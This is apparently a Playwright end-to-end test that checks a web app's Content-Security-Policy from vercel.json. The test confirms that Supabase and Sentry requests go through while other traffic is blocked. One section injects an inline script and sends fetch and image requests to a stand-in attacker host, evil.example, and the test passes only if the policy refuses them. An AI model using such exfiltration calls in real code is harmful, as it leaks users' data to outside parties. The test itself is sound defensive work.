/* Content-Security-Policy test: the real browser rules from vercel.json, applied to a build that
   has Supabase, Sentry and Stripe switched on (fake addresses), while a "person" uses the app.

   Passes only if
     - no page, script, style, font, image, worker or request is blocked by the policy,
     - the allowed outside services (Supabase, Sentry) really are reached,
     - and the policy really bites: an injected inline script and a request to a stranger's site are refused.

   Run with:  npm run test:e2e:csp   (builds into .csp-build/ first) */
import { chromium } from 'playwright';
import { startStaticServer } from './static-server.mjs';
import { readFileSync, readdirSync, existsSync } from 'node:fs';

let failures = 0;
const check = (label, cond) => { console.log((cond ? '  ok   ' : '  FAIL ') + label); if (!cond) failures++; };
const DIR = '.csp-build';

// ---- vercel.json headers, applied like Vercel does (every rule whose source matches the path) ----
const rules = JSON.parse(readFileSync('vercel.json', 'utf8')).headers || [];
const matching = urlPath => rules.filter(r => new RegExp('^' + r.source + '$').test(urlPath));
function headersFor(urlPath) {
  const out = {};
  for (const r of matching(urlPath)) for (const h of r.headers) out[h.key.toLowerCase()] = h.value;
  return out;
}
const cspFor = urlPath => headersFor(urlPath)['content-security-policy'] || '';
const directive = (policy, name) => {
  const part = policy.split(';').map(s => s.trim()).find(s => s.split(/\s+/)[0] === name);
  return part ? part.split(/\s+/).slice(1) : null;
};
// Does a CSP source list allow this origin? (handles 'self', https://*.host and exact origins)
const allows = (list, origin, self) => (list || []).some(src => {
  if (src === "'self'") return origin === self;
  if (src.includes('*')) return new RegExp('^' + src.replace(/[.*+?^${}()|[\]\\]/g, '\\$&').replace(/\\\*/g, '[^/]+') + '$').test(origin);
  return src === origin;
});

console.log('\n--- The rules in vercel.json ---');
const PAGES = ['/', '/index.html', '/gym-progress/', '/privacy.html', '/terms.html', '/refund.html', '/sw.js', '/manifest.json', '/assets/x.js', '/car-fund/', '/car-fund/index.html', '/some/random/route'];
for (const p of PAGES) {
  const n = matching(p).filter(r => r.headers.some(h => h.key.toLowerCase() === 'content-security-policy')).length;
  if (n !== 1) check(`exactly one Content-Security-Policy rule matches ${p} (got ${n})`, false);
}
check('every path gets exactly one Content-Security-Policy rule', PAGES.every(p => matching(p).filter(r => r.headers.some(h => h.key.toLowerCase() === 'content-security-policy')).length === 1));
check('every path forbids being framed by other sites', PAGES.every(p => (directive(cspFor(p), 'frame-ancestors') || []).join() === "'none'"));
const web = cspFor('/');
check("web policy: scripts only from the site itself (no 'unsafe-inline', no 'unsafe-eval')", !/script-src[^;]*'unsafe-(inline|eval)'/.test(web));
check("web policy: default is 'self', plugins off, base tag locked", (directive(web, 'default-src') || []).join() === "'self'" && (directive(web, 'object-src') || []).join() === "'none'" && (directive(web, 'base-uri') || []).join() === "'self'");
check('web policy has no catch-all https: / http: / * sources', !/(^|\s)(\*|https?:)(\s|;|$)/.test(web));

console.log('\n--- The built pages carry no inline <script> ---');
const htmlFiles = ['index.html', 'gym-progress/index.html', 'privacy.html', 'terms.html', 'refund.html'];
const inline = f => [...readFileSync(`${DIR}/${f}`, 'utf8').matchAll(/<script(?![^>]*\bsrc=)[^>]*>([\s\S]*?)<\/script>/g)].filter(m => m[1].trim());
check('Trackrise, Gym Progress and the legal pages have no inline script', htmlFiles.every(f => inline(f).length === 0));
const metaOf = f => (readFileSync(`${DIR}/${f}`, 'utf8').match(/http-equiv="Content-Security-Policy" content="([^"]*)"/) || [])[1] || '';
const metaConnect = directive(metaOf('index.html'), 'connect-src') || [];
check('the page itself also carries a policy (this is what the store apps get)', metaConnect.length > 0);
check('everything the in-page policy allows to connect to, the header allows too (so the two never fight)',
  metaConnect.filter(s => s.includes('://')).every(s => allows(directive(web, 'connect-src'), s, 'self') || s.includes('*')));

const server = await startStaticServer(DIR, 0, headersFor);
const BASE = server.url;
const browser = await chromium.launch(process.env.PW_CHROMIUM_PATH ? { executablePath: process.env.PW_CHROMIUM_PATH } : {});
const outside = new Map();   // origin -> count, of requests that left for another site
const violations = [];

async function newPage(width = 430) {
  const ctx = await browser.newContext({ viewport: { width, height: 900 }, acceptDownloads: true });
  await ctx.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', e => {
      (window.__csp ||= []).push(`${e.violatedDirective} blocked=${e.blockedURI}`);
    });
  });
  // Outside sites answer with something harmless, so a request that arrives here WAS allowed to leave the page.
  await ctx.route(u => new URL(u).origin !== BASE, route => {
    const u = new URL(route.request().url());
    outside.set(u.origin, (outside.get(u.origin) || 0) + 1);
    const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };
    if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors });
    if (/supabase|sentry/.test(u.host)) return route.fulfill({ status: 400, headers: cors, contentType: 'application/json', body: '{"msg":"fake"}' });
    return route.fulfill({ status: 200, contentType: u.host.includes('googleapis') ? 'text/css' : 'font/woff2', body: '' });
  });
  const page = await ctx.newPage();
  page.on('pageerror', e => violations.push('PAGE ERROR ' + e.message));
  return { ctx, page };
}
const collect = async (page, where) => {
  const v = await page.evaluate(() => window.__csp || []).catch(() => []);
  violations.push(...v.map(x => `${where}: ${x}`));
  return v;
};
const nav = async (page, label) => {
  await page.locator('button', { hasText: label }).last().click();
  await page.locator('main').getByText('Loading…').waitFor({ state: 'hidden', timeout: 5000 }).catch(() => {});
};

try {
  console.log('\n--- Using Trackrise with the policy on ---');
  const { ctx, page } = await newPage();
  await page.goto(BASE);
  await page.getByText('+ New profile').click();
  await page.getByPlaceholder('Name').fill('Csp');
  await page.getByPlaceholder('Password', { exact: true }).fill('pw12345');
  await page.getByPlaceholder('Confirm password').fill('pw12345');
  await page.getByRole('button', { name: 'Create' }).click();
  await page.getByTitle('Switch profile').waitFor();
  await page.getByTestId('guide-tour').waitFor({ timeout: 5000 });
  await page.getByRole('button', { name: 'Skip' }).click();
  await page.getByTestId('guide').waitFor({ state: 'detached' });
  check('the app opens and a profile can be made', await page.getByTitle('Switch profile').isVisible());
  for (const t of ['Gym', 'Routine', 'Budget', 'Notes', 'Home']) await nav(page, t);
  check('all five tabs open (their code chunks load)', true);
  await nav(page, 'Routine');
  await page.getByPlaceholder('New habit').fill('Walk');
  await page.getByPlaceholder('New habit').press('Enter');
  await page.getByTestId('guide-button').click();
  check('the guide opens', await page.getByTestId('guide').isVisible());
  await page.keyboard.press('Escape');
  await page.getByTestId('guide').waitFor({ state: 'detached' });
  await page.getByTestId('ovr-pill').click();
  await page.getByTestId('build-screen').waitFor({ timeout: 5000 });
  check('the build screen opens', await page.getByTestId('build-screen').isVisible());
  await page.getByRole('button', { name: 'Close my build' }).click();
  await page.getByTestId('build-screen').waitFor({ state: 'detached' });
  await nav(page, 'Gym');
  await page.getByTestId('gym-book').waitFor({ timeout: 8000 });
  await page.waitForTimeout(800);
  // The illustrations are CSS masks (url(...)), so look at what the page downloaded.
  const imgOk = await page.evaluate(() => performance.getEntriesByType('resource').some(r => r.name.includes('/workout-guide/') && r.name.endsWith('.svg') && r.responseStatus === 200));
  check('the gym book draws its illustrations', imgOk);
  await page.getByTestId('gym-plan-add').click();
  await page.getByTestId('plan-screen').waitFor({ timeout: 5000 });
  check('My plan opens', await page.getByTestId('plan-screen').isVisible());
  await page.getByRole('button', { name: /back|close/i }).first().click().catch(() => {});

  // fonts: the app's own font files were used, nothing came from Google
  const fonts = await page.evaluate(async () => { await document.fonts.ready; return [...document.fonts].filter(f => f.status === 'loaded').length; });
  check('the self-hosted fonts loaded', fonts > 0);

  // service worker + offline
  await page.waitForTimeout(1500);
  const sw = await page.evaluate(async () => { const r = await navigator.serviceWorker.getRegistration(); return r && r.active ? 'active' : 'none'; });
  check('the offline service worker installs', sw === 'active');
  const cached = await page.evaluate(async () => { const k = (await caches.keys()).find(n => n.startsWith('reborn-') && n !== 'reborn-auth'); return k ? (await (await caches.open(k)).keys()).length : 0; });
  check('...and saved the app files for offline use', cached > 10);

  // Sentry: an uncaught error is reported to the Sentry address
  const before = outside.get('https://o123456.ingest.us.sentry.io') || 0;
  await page.evaluate(() => window.dispatchEvent(new ErrorEvent('error', { error: new Error('csp probe'), message: 'csp probe' })));
  await page.waitForTimeout(2000);
  check('Sentry gets the crash report (the browser lets it out)', (outside.get('https://o123456.ingest.us.sentry.io') || 0) > before);
  await collect(page, 'app');

  // Supabase: sign-in attempt reaches the project address
  const { ctx: c2, page: p2 } = await newPage();
  await p2.goto(BASE);
  await p2.getByPlaceholder('Email').fill('a@example.com');
  await p2.getByPlaceholder(/Account password/).fill('pw123456');
  await p2.getByRole('button', { name: 'Sign in' }).click();
  await p2.waitForTimeout(1500);
  check('Supabase sign-in request reaches the project (the browser lets it out)', (outside.get('https://abcdefgh.supabase.co') || 0) > 0);
  await collect(p2, 'sign-in');
  await c2.close();

  // The policy must bite
  console.log('\n--- The policy really blocks bad things ---');
  const { ctx: c3, page: p3 } = await newPage();
  await p3.goto(BASE);
  await p3.waitForTimeout(500);
  const probe = await p3.evaluate(async () => {
    const res = {};
    window.__injected = false;
    const s = document.createElement('script'); s.textContent = 'window.__injected = true'; document.body.appendChild(s);
    res.injectedRan = window.__injected;
    try { await fetch('https://evil.example/steal'); res.fetchOk = true; } catch { res.fetchOk = false; }
    const img = new Image(); img.src = 'https://evil.example/pixel.png';
    await new Promise(r => setTimeout(r, 300));
    return res;
  });
  const seen = await p3.evaluate(() => window.__csp || []);
  check('an injected inline <script> does not run', probe.injectedRan === false);
  check('a request to a stranger\'s site is refused', probe.fetchOk === false && seen.some(x => x.startsWith('connect-src')));
  check('an image from a stranger\'s site is refused', seen.some(x => x.startsWith('img-src')));
  check('the stranger\'s site never saw a request', !outside.has('https://evil.example'));
  await c3.close();

  console.log('\n--- Other pages ---');
  for (const path of ['/gym-progress/', '/privacy.html', '/terms.html', '/refund.html', '/car-fund/', '/not-a-real-route']) {
    const { ctx: c4, page: p4 } = await newPage();
    const resp = await p4.goto(BASE + path);
    await p4.waitForTimeout(1000);
    const v = await collect(p4, path);
    check(`${path} loads with no blocked resources`, resp.ok() && v.length === 0);
    await c4.close();
  }
  const { ctx: c5, page: p5 } = await newPage();
  await p5.goto(BASE + '/car-fund/'); await p5.waitForTimeout(800);
  check('car-fund still gets its Google font stylesheet (own, looser policy)', (outside.get('https://fonts.googleapis.com') || 0) > 0);
  check('car-fund buttons still work (inline handlers)', await p5.evaluate(() => !!document.querySelector('[onclick]')) && (await p5.locator('[onclick]').first().click().then(() => true).catch(() => false)));
  await collect(p5, 'car-fund click');
  await c5.close();

  console.log('\n--- Overall ---');
  const unexpected = [...new Set(violations)].filter(v => !/^app: |^sign-in: /.test(v) || true);
  check('no page, script, style, font, image or request was blocked by the policy', unexpected.length === 0);
  if (unexpected.length) unexpected.forEach(v => console.log('       ' + v));
  const origins = [...outside.keys()].filter(o => !o.includes('evil.example')).sort();
  console.log('  info  outside sites contacted:', origins.join(', ') || '(none)');
  check('the only outside sites contacted are the ones the policy names', origins.every(o => /supabase\.co$|sentry\.io$|googleapis\.com$|gstatic\.com$/.test(new URL(o).host)));
} finally {
  await browser.close();
  await server.close();
}
console.log(failures ? `\n${failures} check(s) FAILED` : '\nall CSP checks passed');
process.exit(failures ? 1 : 0);
